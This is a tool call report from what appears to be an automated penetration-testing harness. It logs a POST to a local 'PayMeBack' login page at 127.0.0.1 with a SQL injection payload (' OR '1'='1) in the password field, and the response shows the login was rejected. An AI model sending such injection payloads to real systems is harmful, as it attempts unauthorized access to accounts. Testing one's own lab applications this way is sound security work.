# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: login_sqli_password_field
- **Call ID**: 3JWiBZ5jDJnenO1chWs1dOWKj6P

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=admin&password=' OR '1'='1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/login
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/login)
[info] request packet (289 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 45

username=admin&password=%27+OR+%271%27%3D%271
[info] remote 127.0.0.1:5003 is open
[info] dns: 122ns, connect: 201.35µs, server: 10.216127ms, total: 21.495655ms
[info] response: HTTP/1.1 200 OK (body size: 1783)
[info] request packet [size:289] saved to /home/djx/yakit-projects/temp/http-request-3278893907.txt
[info] response packet [size:2069] saved to /home/djx/yakit-projects/temp/http-response-4267195380.txt
[info] response packet (2069 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.17
Date: Fri, 04 Dec 2026 01:58:09 GMT
Content-Type: text/html; charset=utf-8
Vary: Cookie
Set-Cookie: session=eyJfZnJlc2giOmZhbHNlfQ.aq3sMQ.yC3v2uwkuNC-D6DdVyaRAsMicxI; HttpOnly; Path=/
Connection: close
Content-Length: 1783

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login - PayMeBack</title>
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css"> 
</head>
<body>
    <nav class="navbar navbar-expand-lg navbar-dark bg-dark">
        <a class="navbar-brand" href="/transactions">PayMeBack</a>
        <div class="collapse navbar-collapse" id="navbarNav">
            <ul class="navbar-nav">
                
                <li class="nav-item">
                    <a class="nav-link" href="/login">Login</a>
                </li> 
                
            </ul>
        </div>
    </nav>
    <div class="container mt-4">
        
<h2>Login</h2>
<form method="POST" action="/login">
    <div class="form-group">
        <label for="username">Username:</label>
        <input type="text" id="username" name="username" class="form-control" required>
    </div>
    <div class="form-group">
        <label for="password">Password:</label>
        <input type="password" id="password" name="password" class="form-control" required>
    </div>
    <button type="submit" class="btn btn-primary">Login</button>
</form>

    
        <div class="alert alert-danger mt-3">
            <ul class="mb-0">
                
                    <li>Invalid credentials, please try again.</li>
                
            </ul>
        </div>
    


    </div>
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.9.2/dist/umd/popper.min.js"></script>
    <script src="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
</body>
</html>
``````````

## STDERR

(empty)
